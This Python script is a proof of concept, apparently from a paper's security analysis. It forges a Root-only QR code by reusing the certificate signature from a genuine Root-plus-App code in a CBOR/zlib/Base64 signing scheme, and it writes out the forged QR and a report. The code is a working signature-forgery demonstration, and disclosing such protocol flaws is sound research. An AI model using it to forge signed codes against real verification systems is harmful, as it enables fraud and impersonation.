"""Demonstration of the cross-mode signature reuse attack (rule R1, Section 5.2).

Input: the genuine Mode B (Root + App) code from the paper (Fig. 4 in v3).
The attacker uses only public data printed in that code:
    forged = {payload: CBOR(cert), payload_sig: cert_sig}
i.e. the Root signature over the certificate is re-presented as a Root-only (Mode A)
payload signature. No private key is used.

Output: forged_mode_a.png (a new QR code, same pipeline CBOR -> ZLIB -> Base64)
and forged_container.txt (what the forged code contains).

Usage:  python cross_mode_demo.py <genuine_chain_qr.png> <out_dir>
"""
import base64
import sys
import zlib
from pathlib import Path

import cbor2
import cv2
import segno


def decode_container(png: Path) -> dict:
    text, _, _ = cv2.QRCodeDetector().detectAndDecode(cv2.imread(str(png)))
    if not text:
        raise SystemExit(f"no QR code found in {png}")
    return cbor2.loads(zlib.decompress(base64.b64decode(text)))


def main() -> None:
    src, out = Path(sys.argv[1]), Path(sys.argv[2])
    out.mkdir(parents=True, exist_ok=True)

    genuine = decode_container(src)
    cert_bytes = cbor2.dumps(genuine["cert"])  # exactly the bytes the Root signed in v1
    forged = {"payload": cert_bytes, "payload_sig": genuine["cert_sig"]}

    blob = base64.b64encode(zlib.compress(cbor2.dumps(forged), 9)).decode("ascii")
    qr = segno.make(blob, error="L")
    qr.save(str(out / "forged_mode_a.png"), scale=6, border=4)

    with open(out / "forged_container.txt", "w", encoding="utf-8") as f:
        f.write(f"genuine container keys : {sorted(genuine)}\n")
        f.write(f"forged container keys  : {sorted(forged)}\n")
        f.write(f"forged payload         : CBOR(cert), {len(cert_bytes)} bytes\n")
        f.write(f"forged payload (hex)   : {cert_bytes.hex()}\n")
        f.write(f"forged payload_sig     : cert_sig copied from the genuine code ({len(forged['payload_sig'])} bytes)\n")
        f.write(f"forged QR              : version {qr.version}, error level {qr.error}\n")
    print((out / "forged_container.txt").read_text(encoding="utf-8"))


if __name__ == "__main__":
    main()
